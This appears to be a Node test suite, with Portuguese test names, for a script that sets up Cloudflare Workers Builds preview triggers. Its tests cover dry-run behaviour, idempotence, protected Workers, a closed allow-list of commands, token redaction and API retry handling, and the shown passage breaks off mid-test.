import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import {
  ALLOWED_COMMANDS,
  checkIdFormat,
  expectedTriggers,
  isValidRootDirectory,
  PROTECTED_WORKERS,
  run,
  validateConfig,
} from "./setup-builds.mjs";

const EXAMPLE_PATH = new URL("../sites.example.json", import.meta.url);
const EXAMPLE = JSON.parse(readFileSync(EXAMPLE_PATH, "utf8"));

const site = (repo, repo_id, extra = {}) => ({
  repo,
  repo_id,
  worker: repo,
  worker_confirmed: true,
  type: "A",
  batch: 1,
  root_directory: "/",
  build_command: "",
  production_command: "npx wrangler deploy",
  preview_command: "npx wrangler versions upload",
  ...extra,
});

const CFG = {
  provider: { type: "github", account_id: "7000", account_name: "org-teste" },
  production_branch: "main",
  reference_worker: "veredascafe",
  sites: [
    site("alfa", "101"),
    site("beta", "102", { type: "B", worker: "beta-worker" }),
    site("gama", "103", { type: "C", build_command: "npx opennextjs-cloudflare build" }),
    site("delta", "104", { type: "D", batch: 2, build_command: ALLOWED_COMMANDS.build_command[2] }),
    site("epsilon", "105", { batch: 2, worker_confirmed: false }),
  ],
};
const BATCH_1 = ["alfa", "beta-worker", "gama"];

const TOKEN = "token-falso-de-teste-nao-e-segredo";
const ACCOUNT = "0123456789abcdef0123456789abcdef";
const ENV = { CLOUDFLARE_API_TOKEN: TOKEN, CLOUDFLARE_ACCOUNT_ID: ACCOUNT };

function fakeAccount({ cfg = CFG, workers, tokens, reference = true, respond, perPage = 50 } = {}) {
  const names = workers ?? [...cfg.sites.map((s) => s.worker), ...PROTECTED_WORKERS];
  const state = {
    scripts: names.map((id) => ({ id, tag: `tag-${id}` })),
    tokens: tokens ?? [{ build_token_uuid: "bt-1", build_token_name: "Token do painel" }],
    connections: [],
    triggers: [],
    calls: [],
  };
  if (reference) {
    state.triggers.push({
      trigger_uuid: "g-vitor",
      external_script_id: "tag-veredascafe",
      branch_includes: ["main"],
      branch_excludes: [],
      build_command: "npx opennextjs-cloudflare build",
      deploy_command: "npx wrangler deploy",
      root_directory: "/",
      path_includes: ["*"],
      path_excludes: [],
      repo_connection: {
        provider_type: "github",
        provider_account_id: cfg.provider.account_id,
        repo_id: "999000111",
        repo_name: "veredascafe",
      },
    });
  }
  const response = (status, json) => new Response(JSON.stringify(json), { status });
  const ok = (result, extra = {}) => response(200, { success: true, errors: [], messages: [], result, ...extra });
  const error = (status, code, message) => response(status, { success: false, errors: [{ code, message }] });
  const withConnection = (g) => {
    if (g.repo_connection || !g.repo_connection_uuid) return g;
    const c = state.connections.find((x) => x.repo_connection_uuid === g.repo_connection_uuid);
    return { ...g, repo_connection: c };
  };
  const fetch = async (url, init = {}) => {
    const method = init.method ?? "GET";
    const u = new URL(url);
    const path = u.pathname.replace(`/client/v4/accounts/${ACCOUNT}`, "");
    const body = init.body ? JSON.parse(init.body) : undefined;
    state.calls.push({ method, path, body, url, authorization: init.headers?.Authorization });
    if (init.headers?.Authorization !== `Bearer ${TOKEN}`) return error(403, 10000, "Authentication error");
    const override = respond?.({ method, path, body, error });
    if (override) return override;
    if (method === "GET" && path === "/workers/scripts") return ok(state.scripts);
    if (method === "GET" && path === "/builds/tokens") {
      const page = Number(u.searchParams.get("page") ?? 1);
      const total_pages = Math.max(1, Math.ceil(state.tokens.length / perPage));
      const slice = state.tokens.slice((page - 1) * perPage, page * perPage);
      return ok(slice, { result_info: { page: page, total_pages } });
    }
    if (method === "POST" && path === "/builds/tokens") {
      const t = { build_token_uuid: `bt-${state.tokens.length + 1}`, build_token_name: body.build_token_name };
      state.tokens.push(t);
      return ok(t);
    }
    const m = path.match(/^\/builds\/workers\/([^/]+)\/triggers$/);
    if (method === "GET" && m) {
      return ok(state.triggers.filter((g) => g.external_script_id === m[1]).map(withConnection));
    }
    if (method === "PUT" && path === "/builds/repos/connections") {
      let c = state.connections.find((x) => x.repo_id === body.repo_id);
      if (!c) {
        c = { ...body, repo_connection_uuid: `rc-${state.connections.length + 1}` };
        state.connections.push(c);
      }
      return ok(c);
    }
    if (method === "POST" && path === "/builds/triggers") {
      const g = { ...body, trigger_uuid: `g-${state.triggers.length + 1}` };
      state.triggers.push(g);
      return ok(g);
    }
    return error(404, 404, "rota não simulada");
  };
  const writes = () => state.calls.filter((c) => c.method !== "GET");
  const triggersFor = (worker) => state.triggers.filter((g) => g.external_script_id === `tag-${worker}`);
  const addManualTrigger = (s, extra = {}) => {
    const g = {
      trigger_uuid: `g-manual-${state.triggers.length + 1}`,
      trigger_name: "Feito no painel",
      external_script_id: `tag-${s.worker}`,
      branch_includes: ["main"],
      branch_excludes: [],
      build_command: s.build_command,
      deploy_command: s.production_command,
      root_directory: s.root_directory,
      path_includes: ["*"],
      path_excludes: [],
      repo_connection: {
        provider_type: "github",
        provider_account_id: cfg.provider.account_id,
        repo_id: s.repo_id,
        repo_name: s.repo,
      },
      ...extra,
    };
    state.triggers.push(g);
    return g;
  };
  const manualPreview = (s, extra = {}) =>
    addManualTrigger(s, {
      branch_includes: ["*"],
      branch_excludes: [cfg.production_branch],
      deploy_command: s.preview_command,
      ...extra,
    });
  return { state, fetch, writes, triggersFor, addManualTrigger, manualPreview };
}

async function invoke(argv, { env = ENV, account = fakeAccount(), cfg = CFG, readFile } = {}) {
  const lines = [];
  const waits = [];
  const read = readFile ?? (cfg ? () => JSON.stringify(cfg) : undefined);
  const code = await run({
    argv,
    env,
    fetch: account.fetch,
    output: (l) => lines.push(l),
    wait: async (ms) => {
      waits.push(ms);
    },
    ...(read ? { readFile: read } : {}),
  });
  return { code, text: lines.join("\n"), lines, account, waits };
}

const count = (text, snippet) => text.split(snippet).length - 1;
const ALFA = CFG.sites[0];
const APPLY_ALPHA = ["--apply", "--site", "alfa"];
const PREVIEW = "- prévia (outras branches):";
const PRODUCTION = "- produção (branch main):";

test("sites.example.json: válido, pequeno, sem os dois do Vitor", () => {
  const n = EXAMPLE.sites.length;
  assert.deepEqual(validateConfig(EXAMPLE), []);
  assert.ok(n >= 2 && n <= 3);
  for (const forbidden of PROTECTED_WORKERS) {
    assert.ok(!EXAMPLE.sites.some((s) => s.repo === forbidden || s.worker === forbidden));
  }
  assert.deepEqual(PROTECTED_WORKERS, ["veredascafe", "cafeluziania"]);
});

test("sites.example.json: a simulação sem token lista todos os Workers, sem chamar a API", async () => {
  const n = EXAMPLE.sites.length;
  const r = await invoke(["--sites-json", fileURLToPath(EXAMPLE_PATH)], { env: {}, cfg: null });
  assert.equal(r.code, 0);
  assert.equal(r.account.state.calls.length, 0);
  for (const s of EXAMPLE.sites) assert.ok(r.text.includes(`${s.repo} -> Worker ${s.worker}`), s.repo);
  assert.equal(count(r.text, " -> Worker "), n);
  assert.equal(count(r.text, PREVIEW), n);
  assert.equal(count(r.text, PRODUCTION), 0);
  assert.ok(r.text.includes(`${n} Workers, ${n} gatilhos no plano`));
});

test("sem --sites-json e sem sites.json no disco: erro que aponta o modelo, sem chamada", async () => {
  const r = await invoke([], {
    readFile: () => {
      throw Object.assign(new Error("ENOENT: no such file or directory"), { code: "ENOENT" });
    },
  });
  assert.equal(r.code, 1);
  assert.match(r.text, /sites\.json \(ENOENT\)\. O sites\.json fica fora do git; aponte o arquivo com --sites-json/);
  assert.equal(r.account.state.calls.length, 0);
});

test("um site novo e válido não quebra nada: as contagens saem da lista", async () => {
  const larger = { ...CFG, sites: [...CFG.sites, site("cliente-novo", "424242", { batch: 1 })] };
  assert.deepEqual(validateConfig(larger), []);
  const r = await invoke([], { env: {}, cfg: larger });
  assert.equal(r.code, 0);
  assert.equal(count(r.text, " -> Worker "), CFG.sites.length + 1);
  assert.ok(r.text.includes(`${CFG.sites.length + 1} Workers, ${CFG.sites.length + 1} gatilhos no plano`));
});

const N = CFG.sites.length;

test("gatilhos desejados: a prévia cobre as outras branches; o de produção só serve para reconhecer", () => {
  const [production, preview] = expectedTriggers(CFG.sites[2], "main");
  assert.deepEqual(production.body.branch_includes, ["main"]);
  assert.deepEqual(production.body.branch_excludes, []);
  assert.equal(production.body.deploy_command, "npx wrangler deploy");
  assert.deepEqual(preview.body.branch_includes, ["*"]);
  assert.deepEqual(preview.body.branch_excludes, ["main"]);
  assert.equal(preview.body.deploy_command, "npx wrangler versions upload");
  assert.equal(preview.body.build_command, "npx opennextjs-cloudflare build");
});

test("simulação sem token: lista os Workers e só o gatilho de prévia, sem chamar a API", async () => {
  const r = await invoke([], { env: {} });
  assert.equal(r.code, 0);
  assert.equal(r.account.state.calls.length, 0);
  assert.match(r.text, /MODO: SIMULAÇÃO/);
  assert.ok(r.text.includes("beta -> Worker beta-worker"));
  assert.equal(count(r.text, " -> Worker "), N);
  assert.equal(count(r.text, PREVIEW), N);
  assert.equal(count(r.text, PRODUCTION), 0);
  assert.ok(r.text.includes(`${N} Workers, ${N} gatilhos no plano`));
  assert.equal(count(r.text, "[nome do Worker não confirmado pelo código]"), 1);
});

test("simulação com token: só a prévia de cada Worker, com zero chamada de escrita", async () => {
  const r = await invoke([]);
  assert.equal(r.code, 0);
  assert.equal(count(r.text, " -> Worker "), N);
  assert.equal(count(r.text, `${PREVIEW} FALTA. Seria criado`), N);
  assert.equal(count(r.text, PRODUCTION), 0);
  assert.equal(count(r.text, "publicação: npx wrangler deploy"), 0);
  assert.equal(count(r.text, "publicação: npx wrangler versions upload"), N);
  assert.equal(count(r.text, "build: npx opennextjs-cloudflare build"), 1);
  assert.ok(r.text.includes(`${N} seriam criados`));
  assert.match(r.text, /nenhuma escrita foi feita/);
  assert.ok(r.account.state.calls.length > N);
  assert.deepEqual(r.account.writes(), []);
  assert.equal(r.account.state.triggers.length, 1); // Existing protected Worker
});

test("--apply duas vezes no mesmo site não duplica gatilho", async () => {
  const account = fakeAccount();

  const first = await invoke(APPLY_ALPHA, { account });
  assert.equal(first.code, 0);
  assert.equal(account.triggersFor("alfa").length, 1);
  assert.deepEqual(
    account.writes().map((c) => `${c.method} ${c.path}`),
    ["PUT /builds/repos/connections", "POST /builds/triggers"],
  );
  assert.equal(count(first.text, "CRIADO"), 1);

  const before = account.writes().length;
  const second = await invoke(APPLY_ALPHA, { account });
  assert.equal(second.code, 0);
  assert.equal(account.writes().length, before, "a segunda rodada não pode escrever nada");
  assert.equal(account.triggersFor("alfa").length, 1);
  assert.equal(account.state.connections.length, 1);
  assert.equal(count(second.text, "já existe, igual. Nada a fazer"), 1);
  assert.equal(count(second.text, "CRIADO"), 0);

  const third = await invoke([], { account });
  assert.ok(third.text.includes(`1 gatilhos de prévia já existiam, ${N - 1} seriam criados`));
});

test("o gatilho criado leva a tag do Worker, a ligação do repositório e o token de build", async () => {
  const account = fakeAccount();
  await invoke(["--apply", "--site", "beta", "--trigger", "preview"], { account });
  const [put, post] = account.writes();
  assert.deepEqual(put.body, {
    provider_type: "github",
    provider_account_id: "7000",
    provider_account_name: "org-teste",
    repo_id: "102",
    repo_name: "beta",
  });
  assert.deepEqual(post.body, {
    trigger_name: "Branch previews",
    build_command: "",
    deploy_command: "npx wrangler versions upload",
    root_directory: "/",
    branch_includes: ["*"],
    branch_excludes: ["main"],
    path_includes: ["*"],
    path_excludes: [],
    external_script_id: "tag-beta-worker",
    build_token_uuid: "bt-1",
    repo_connection_uuid: "rc-1",
  });
});

test("lote inteiro: só gatilhos de prévia; nenhum de produção é criado, com ou sem --trigger preview", async () => {
  for (const extra of [[], ["--trigger", "preview"]]) {
    const account = fakeAccount();
    const r = await invoke(["--apply", "--batch", "1", ...extra], { account });
    assert.equal(r.code, 0);
    const created = account.state.triggers.filter((g) => g.trigger_uuid !== "g-vitor");
    assert.equal(created.length, BATCH_1.length);
    for (const g of created) {
      assert.deepEqual(g.branch_includes, ["*"]);
      assert.deepEqual(g.branch_excludes, ["main"]);
      assert.equal(g.deploy_command, "npx wrangler versions upload");
    }
    assert.deepEqual(created.map((g) => g.external_script_id).sort(), BATCH_1.map((n) => `tag-${n}`).sort());
    assert.ok(!r.text.includes("produção (branch main):"));
    for (const c of account.writes()) assert.ok(!JSON.stringify(c.body).includes("wrangler deploy"));
  }
});

test("gatilho de produção está bloqueado: --trigger production e todos são recusados sem chamar a API", async () => {
  const cases = [
    ["--apply", "--site", "alfa", "--trigger", "production"],
    ["--apply", "--batch", "1", "--trigger", "production"],
    ["--apply", "--batch", "1", "--trigger", "all"],
    ["--trigger", "all"],
    ["--site", "alfa", "--trigger", "production"],
  ];
  for (const argv of cases) {
    const r = await invoke(argv);
    assert.equal(r.code, 1, argv.join(" "));
    assert.match(r.text, /está bloqueado nesta versão: o gatilho de produção \(main\) só entra com liberação do dono/);
    assert.equal(r.account.state.calls.length, 0, argv.join(" "));
  }
});

test("Veredas e Café Luziânia: recusados pelo filtro e pelo sites.json, e nunca recebem escrita", async () => {
  for (const name of PROTECTED_WORKERS) {
    const r = await invoke(["--apply", "--site", name]);
    assert.equal(r.code, 1);
    assert.match(r.text, /nunca é tocado/);
    assert.equal(r.account.state.calls.length, 0);
  }
  const withProtectedWorker = { ...CFG, sites: [...CFG.sites, site("veredascafe", "1")] };
  const r = await invoke([], { cfg: withProtectedWorker });
  assert.equal(r.code, 1);
  assert.match(r.text, /nunca é tocado/);
  assert.equal(r.account.state.calls.length, 0);

  const account = fakeAccount();
  for (const batch of [1, 2]) {
    const confirmed = { ...CFG, sites: CFG.sites.map((site) => ({ ...site, worker_confirmed: true })) };
    const result = await invoke(["--apply", "--batch", String(batch)], { account, cfg: confirmed });
    assert.equal(result.code, 0);
  }
  assert.equal(account.state.triggers.length, 1 + N);
  assert.equal(account.triggersFor("veredascafe").length, 1);
  assert.equal(account.triggersFor("cafeluziania").length, 0);
  for (const c of account.writes()) {
    const target = JSON.stringify(c.body);
    assert.ok(!target.includes("veredascafe") && !target.includes("cafeluziania"));
  }
});

test("uso errado é recusado sem chamar a API", async () => {
  const cases = [
    [["--apply"], ENV, /exige --site ou --batch/],
    [["--apply", "--trigger", "preview"], ENV, /exige --site ou --batch/],
    [["--apply", "--site", "alfa"], {}, /CLOUDFLARE_API_TOKEN/],
    [["--site", "nao-existe"], ENV, /não está no sites.json/],
    [["--unknown-option"], ENV, /opção desconhecida/],
    [["--trigger", "tudo"], ENV, /aceita só preview/],
    [["--batch", "99"], ENV, /nenhum site com esse filtro/],
  ];
  for (const [argv, env, expected] of cases) {
    const r = await invoke(argv, { env });
    assert.equal(r.code, 1, argv.join(" "));
    assert.match(r.text, expected);
    assert.equal(r.account.state.calls.length, 0, argv.join(" "));
  }
});

test("o token nunca aparece na saída, nem em erro da API", async () => {
  const sim = await invoke([]);
  assert.ok(!sim.text.includes(TOKEN));
  const applied = await invoke(["--apply", "--batch", "1"]);
  assert.ok(!applied.text.includes(TOKEN));
  assert.ok(applied.account.state.calls.every((c) => c.authorization === `Bearer ${TOKEN}`));

  const rejected = await invoke([], { env: { ...ENV, CLOUDFLARE_API_TOKEN: "outro-token-errado" } });
  assert.equal(rejected.code, 1);
  assert.ok(!rejected.text.includes("outro-token-errado"));
  assert.match(rejected.text, /Authentication error/);
});

test("Worker que ainda não existe na conta: avisa, não escreve e sai com pendência", async () => {
  const account = fakeAccount({ workers: ["alfa", "beta-worker", ...PROTECTED_WORKERS] });
  const r = await invoke(["--apply", "--batch", "1"], { account });
  assert.equal(r.code, 2);
  assert.match(r.text, /gama: Worker gama não existe na conta/);
  assert.equal(account.state.triggers.length, 1 + 2);
  assert.equal(account.triggersFor("gama").length, 0);
});

test("identificadores do GitHub em formato diferente do da conta: para antes de escrever", async () => {
  const account = fakeAccount();
  account.state.triggers[0].repo_connection.provider_account_id = "org-teste";
  account.state.triggers[0].repo_connection.repo_id = "veredascafe";
  const r = await invoke(APPLY_ALPHA, { account });
  assert.equal(r.code, 1);
  assert.match(r.text, /não batem com os da conta/);
  assert.deepEqual(account.writes(), []);
});

test("sem gatilho de referência: só aplica com --skip-verification", async () => {
  const account = fakeAccount({ reference: false });
  const r = await invoke(APPLY_ALPHA, { account });
  assert.equal(r.code, 1);
  assert.match(r.text, /--skip-verification/);
  assert.deepEqual(account.writes(), []);
  const r2 = await invoke([...APPLY_ALPHA, "--skip-verification"], { account });
  assert.equal(r2.code, 0);
  assert.equal(account.triggersFor("alfa").length, 1);
});

test("token de build: usa o que existe; sem nenhum, só cria com id e segredo no ambiente", async () => {
  const args = APPLY_ALPHA;
  const noToken = fakeAccount({ tokens: [] });
  const r = await invoke(args, { account: noToken });
  assert.equal(r.code, 1);
  assert.match(r.text, /não tem token de build/);
  assert.deepEqual(noToken.writes(), []);

  const secret = "segredo-falso-de-teste";
  const r2 = await invoke(args, {
    account: noToken,
    env: { ...ENV, CLOUDFLARE_BUILD_TOKEN_ID: "id-1", CLOUDFLARE_BUILD_TOKEN_SECRET: secret },
  });
  assert.equal(r2.code, 0);
  assert.ok(!r2.text.includes(secret));
  assert.equal(noToken.writes()[0].path, "/builds/tokens");
  assert.equal(noToken.triggersFor("alfa")[0].build_token_uuid, "bt-1");

  const two = fakeAccount({
    tokens: [
      { build_token_uuid: "bt-a", build_token_name: "A" },
      { build_token_uuid: "bt-b", build_token_name: "B" },
    ],
  });
  const r3 = await invoke(args, { account: two });
  assert.equal(r3.code, 1);
  assert.match(r3.text, /CLOUDFLARE_BUILD_TOKEN_NAME/);
  const r4 = await invoke(args, { account: two, env: { ...ENV, CLOUDFLARE_BUILD_TOKEN_NAME: "B" } });
  assert.equal(r4.code, 0);
  assert.equal(two.triggersFor("alfa")[0].build_token_uuid, "bt-b");
});

async function expectWorkerUntouched(account, argv = APPLY_ALPHA) {
  const before = account.triggersFor("alfa").length;
  const r = await invoke(argv, { account });
  assert.equal(r.code, 2);
  assert.deepEqual(account.writes(), [], "não pode haver escrita");
  assert.equal(account.triggersFor("alfa").length, before);
  assert.match(r.text, /DIFERENTE do sites.json. Não mexo/);
  assert.match(r.text, /Pendências:\n {2}- alfa: gatilho "Feito no painel" não bate com o sites.json/);
  assert.equal(count(r.text, "CRIADO"), 0);
  return r;
}

test('item 3: gatilho com branch_includes ["*"] feito no painel vira pendência e nada é criado por cima', async () => {
  const account = fakeAccount();
  account.addManualTrigger(ALFA, { branch_includes: ["*"], branch_excludes: [] });
  const r = await expectWorkerUntouched(account);
  assert.match(r.text, /branch_includes: na conta \["\*"\]/);
  assert.equal(count(r.text, "FALTA, mas não crio"), 1);
});

test("item 3: num lote, só o Worker com o gatilho estranho fica intocado; a saída é 2", async () => {
  const account = fakeAccount();
  account.addManualTrigger(ALFA, { branch_includes: ["*"], branch_excludes: [] });
  const r = await invoke(["--apply", "--batch", "1"], { account });
  assert.equal(r.code, 2);
  assert.equal(account.triggersFor("alfa").length, 1);
  assert.equal(account.triggersFor("beta-worker").length, 1);
  assert.equal(account.triggersFor("gama").length, 1);
  for (const c of account.writes()) assert.ok(!JSON.stringify(c.body).includes("tag-alfa"));
});

test("item 4: a comparação olha comandos, pasta, branches, caminhos, repositório e conta do GitHub", async () => {
  const another = { provider_type: "github", repo_name: "alfa" };
  const cases = [
    [{ build_command: "npm run build" }, /build_command: na conta "npm run build", no sites.json ""/],
    [{ deploy_command: "npx wrangler deploy" }, /deploy_command: na conta "npx wrangler deploy"/],
    [{ root_directory: "site" }, /root_directory: na conta "site", no sites.json "\/"/],
    [{ branch_includes: ["develop"] }, /branch_includes: na conta \["develop"\], no sites.json \["\*"\]/],
    [{ branch_excludes: [] }, /branch_excludes: na conta \[\], no sites.json \["main"\]/],
    [{ branch_excludes: ["main", "homolog"] }, /branch_excludes: na conta \["main","homolog"\]/],
    [{ path_includes: ["docs/*"] }, /path_includes: na conta \["docs\/\*"\], no sites.json \["\*"\]/],
    [{ path_excludes: ["*.md"] }, /path_excludes: na conta \["\*\.md"\], no sites.json \[\]/],
    [
      { repo_connection: { ...another, provider_account_id: "7000", repo_id: "102" } },
      /repo_id: na conta "102", no sites.json "101"/,
    ],
    [
      { repo_connection: { ...another, provider_account_id: "8888", repo_id: "101" } },
      /provider_account_id: na conta "8888", no sites.json "7000"/,
    ],
    [{ repo_connection: undefined }, /repo_connection: a conta não informou/],
  ];
  for (const [extra, expected] of cases) {
    const account = fakeAccount();
    account.manualPreview(ALFA, extra);
    const r = await expectWorkerUntouched(account);
    assert.ok(!r.text.includes("já existe, igual"), JSON.stringify(extra));
    assert.match(r.text, expected);
  }
});

test("item 4: prévia igual feita no painel é reconhecida (ordem das listas e repo_id numérico não importam)", async () => {
  const account = fakeAccount();
  account.manualPreview(ALFA, {
    repo_connection: { provider_type: "github", provider_account_id: 7000, repo_id: 101, repo_name: "alfa" },
  });
  const r = await invoke(APPLY_ALPHA, { account });
  assert.equal(r.code, 0);
  assert.equal(count(r.text, "já existe, igual. Nada a fazer"), 1);
  assert.deepEqual(account.writes(), []);
  assert.equal(account.triggersFor("alfa").length, 1);
});

test("item 4: gatilho de produção igual ao esperado é reconhecido e não é alterado; só a prévia é criada", async () => {
  const account = fakeAccount();
  const production = account.addManualTrigger(ALFA);
  const copy = structuredClone(production);
  const r = await invoke(APPLY_ALPHA, { account });
  assert.equal(r.code, 0);
  assert.equal(count(r.text, `${PRODUCTION} já existe, igual. Não é criado nem alterado por este script`), 1);
  assert.equal(count(r.text, "CRIADO"), 1);
  assert.equal(account.triggersFor("alfa").length, 2);
  assert.deepEqual(account.triggersFor("alfa")[0], copy);
  assert.deepEqual(account.triggersFor("alfa")[1].branch_excludes, ["main"]);
});

test("item 4: gatilho de produção com comando diferente trava o Worker inteiro (nem a prévia é criada)", async () => {
  const account = fakeAccount();
  account.addManualTrigger(ALFA, { deploy_command: "npx wrangler deploy --minify" });
  const r = await expectWorkerUntouched(account);
  assert.match(r.text, /deploy_command: na conta "npx wrangler deploy --minify"/);
  assert.equal(account.triggersFor("alfa")[0].deploy_command, "npx wrangler deploy --minify");
});

test("item 4: a simulação também acusa o gatilho estranho e sai com pendência", async () => {
  const account = fakeAccount();
  account.addManualTrigger(ALFA, { branch_includes: ["*"], branch_excludes: [] });
  const r = await invoke(["--site", "alfa"], { account });
  assert.equal(r.code, 2);
  assert.ok(!r.text.includes("Seria criado"));
  assert.match(r.text, /0 seriam criados, 1 diferentes \(1 não criados por isso\)/);
});

test("item 4: dois gatilhos iguais no mesmo Worker viram pendência", async () => {
  const account = fakeAccount();
  account.manualPreview(ALFA);
  account.manualPreview(ALFA);
  const r = await expectWorkerUntouched(account);
  assert.match(r.text, /repetido/);
});

test("item 4: gatilho apagado (deleted_on) é ignorado, seja estranho ou igual", async () => {
  const unknown = fakeAccount();
  unknown.addManualTrigger(ALFA, { branch_includes: ["*"], deleted_on: "2026-11-01T10:00:00Z" });
  const r = await invoke(APPLY_ALPHA, { account: unknown });
  assert.equal(r.code, 0);
  assert.equal(count(r.text, "CRIADO"), 1);
  assert.equal(unknown.triggersFor("alfa").filter((g) => !g.deleted_on).length, 1);

  const match = fakeAccount();
  match.manualPreview(ALFA, { deleted_on: "2026-11-01T10:00:00Z" });
  const r2 = await invoke(APPLY_ALPHA, { account: match });
  assert.equal(r2.code, 0);
  assert.ok(!r2.text.includes("já existe, igual"));
  assert.equal(count(r2.text, "CRIADO"), 1);
});

test("paginação: o token de build que está na terceira página é achado", async () => {
  const tokens = Array.from({ length: 5 }, (_, k) => ({ build_token_uuid: `bt-${k}`, build_token_name: `T${k}` }));
  const account = fakeAccount({ tokens, perPage: 2 });
  const r = await invoke(APPLY_ALPHA, { account, env: { ...ENV, CLOUDFLARE_BUILD_TOKEN_NAME: "T4" } });
  assert.equal(r.code, 0);
  const pages = account.state.calls.filter((c) => c.path === "/builds/tokens").map((c) => new URL(c.url).search);
  assert.deepEqual(pages, ["?page=1&per_page=50", "?page=2&per_page=50", "?page=3&per_page=50"]);
  assert.equal(account.triggersFor("alfa")[0].build_token_uuid, "bt-4");

  const r2 = await invoke(APPLY_ALPHA, { account: fakeAccount({ tokens, perPage: 2 }) });
  assert.equal(r2.code, 1);
  assert.match(r2.text, /há 5 tokens de build/);
});

test("paginação: erro numa página do meio para tudo, sem escrita", async () => {
  const tokens = Array.from({ length: 5 }, (_, k) => ({ build_token_uuid: `bt-${k}`, build_token_name: `T${k}` }));
  const account = fakeAccount({
    tokens,
    perPage: 2,
    respond: ({ path, error }) =>
      path === "/builds/tokens" && account.state.calls.at(-1).url.includes("page=2")
        ? error(403, 10000, "Forbidden")
        : undefined,
  });
  const r = await invoke(APPLY_ALPHA, { account });
  assert.equal(r.code, 1);
  assert.match(r.text, /ERRO: API GET \/builds\/tokens\?page=2&per_page=50: HTTP 403 \(10000 Forbidden\)/);
  assert.deepEqual(account.writes(), []);
});

test("status HTTP de erro: 400, 401, 403 e 404 param na hora, sem nova tentativa e sem escrita", async () => {
  for (const status of [400, 401, 403, 404]) {
    const account = fakeAccount({
      respond: ({ path, error }) => (path === "/workers/scripts" ? error(status, 1234, "recusado") : undefined),
    });
    const r = await invoke(APPLY_ALPHA, { account });
    assert.equal(r.code, 1, String(status));
    assert.ok(r.text.includes(`ERRO: API GET /workers/scripts: HTTP ${status} (1234 recusado)`), String(status));
    assert.equal(account.state.calls.length, 1, String(status));
    assert.deepEqual(r.waits, []);
  }
});

test("status HTTP de erro: 200 com success false e resposta sem JSON também são erro", async () => {
  const fake = fakeAccount({
    respond: ({ path }) =>
      path === "/workers/scripts"
        ? new Response(JSON.stringify({ success: false, errors: [{ code: 7, message: "falhou" }] }), { status: 200 })
        : undefined,
  });
  const r = await invoke(APPLY_ALPHA, { account: fake });
  assert.equal(r.code, 1);
  assert.match(r.text, /HTTP 200 \(7 falhou\)/);
  assert.deepEqual(fake.writes(), []);

  const html = fakeAccount({
    respond: ({ path }) =>
      path === "/workers/scripts" ? new Response("<html>bloqueado</html>", { status: 200 }) : undefined,
  });
  const r2 = await invoke(APPLY_ALPHA, { account: html });
  assert.equal(r2.code, 1);
  assert.match(r2.text, /ERRO: API GET \/workers\/scripts: HTTP 200$/m);
  assert.deepEqual(html.writes(), []);
});

test("status HTTP de erro na escrita: para no primeiro erro e não cria o gatilho", async () => {
  const account = fakeAccount({
    respond: ({ method, path, error }) =>
      method === "PUT" && path === "/builds/repos/connections" ? error(403, 10000, "sem permissão") : undefined,
  });
  const r = await invoke(["--apply", "--batch", "1"], { account });
  assert.equal(r.code, 1);
  assert.match(r.text, /ERRO: API PUT \/builds\/repos\/connections: HTTP 403/);
  assert.match(r.text, /O que já foi criado continua criado/);
  assert.equal(account.state.triggers.length, 1);
  assert.equal(account.writes().length, 1);
});

function failFirst(times, status, when, headers) {
  let remaining = times;
  return (callInfo) => {
    if (!when(callInfo) || remaining === 0) return undefined;
    remaining--;
    return new Response(JSON.stringify({ success: false, errors: [{ code: status, message: "tente depois" }] }), {
      status,
      headers,
    });
  };
}

test("429 e 5xx na leitura: nova tentativa com espera crescente, e segue", async () => {
  for (const status of [429, 500, 502, 503]) {
    const account = fakeAccount({ respond: failFirst(2, status, (c) => c.path === "/workers/scripts") });
    const r = await invoke(APPLY_ALPHA, { account });
    assert.equal(r.code, 0, String(status));
    assert.deepEqual(r.waits, [1000, 2000]);
    assert.equal(account.state.calls.filter((c) => c.path === "/workers/scripts").length, 3);
    assert.ok(r.text.includes(`HTTP ${status}; nova tentativa 1 de 3 em 1 s`));
    assert.equal(account.triggersFor("alfa").length, 1);
  }
});

test("429 e 5xx que não passam: desiste depois de 3 novas tentativas, com erro e sem escrita", async () => {
  for (const status of [429, 503]) {
    const account = fakeAccount({ respond: failFirst(99, status, (c) => c.path === "/workers/scripts") });
    const r = await invoke(APPLY_ALPHA, { account });
    assert.equal(r.code, 1);
    assert.deepEqual(r.waits, [1000, 2000, 4000]);
    assert.equal(account.state.calls.length, 4);
    assert.ok(r.text.includes(`ERRO: API GET /workers/scripts: HTTP ${status}`));
    assert.deepEqual(account.writes(), []);
  }
});

test("429 com Retry-After: espera o que a API pediu, com teto de 60 s", async () => {
  const asks = (value) =>
    fakeAccount({ respond: failFirst(1, 429, (c) => c.path === "/workers/scripts", { "Retry-After": value }) });
  assert.deepEqual((await invoke(APPLY_ALPHA, { account: asks("7") })).waits, [7000]);
  assert.deepEqual((await invoke(APPLY_ALPHA, { account: asks("3600") })).waits, [60000]);
  assert.deepEqual((await invoke(APPLY_ALPHA, { account: asks("amanhã") })).waits, [1000]);
});

test("criação do gatilho: 429 repete; 5xx não repete, para não arriscar gatilho em dobro", async () => {
  const noPost = (c) => c.method === "POST" && c.path === "/builds/triggers";

  const limit = fakeAccount({ respond: failFirst(1, 429, noPost) });
  const r = await invoke(APPLY_ALPHA, { account: limit });
  assert.equal(r.code, 0);
  assert.deepEqual(r.waits, [1000]);
  assert.equal(limit.triggersFor("alfa").length, 1);

  const broken = fakeAccount({ respond: failFirst(1, 502, noPost) });
  const r2 = await invoke(APPLY_ALPHA, { account: broken });
  assert.equal(r2.code, 1);
  assert.deepEqual(r2.waits, []);
  assert.equal(broken.state.calls.filter(noPost).length, 1);
  assert.match(r2.text, /ERRO: API POST \/builds\/triggers: HTTP 502/);
  const r3 = await invoke(APPLY_ALPHA, { account: broken });
  assert.equal(r3.code, 0);
  assert.equal(broken.triggersFor("alfa").length, 1);
});

const withBeta = (extra) => ({ ...CFG, sites: [ALFA, { ...CFG.sites[1], ...extra }] });
const errorsFor = (extra) => validateConfig(withBeta(extra)).join("\n");

test("item 2: só os comandos da lista fechada são aceitos", () => {
  assert.deepEqual(validateConfig(CFG), []);
  for (const [field, allowed] of Object.entries(ALLOWED_COMMANDS)) {
    for (const command of allowed) {
      if (command !== "") assert.equal(errorsFor({ [field]: command }), "", `${field}: ${command}`);
    }
  }
  assert.ok(ALLOWED_COMMANDS.build_command.includes(""));
  assert.deepEqual(ALLOWED_COMMANDS.production_command, ["npx wrangler deploy"]);
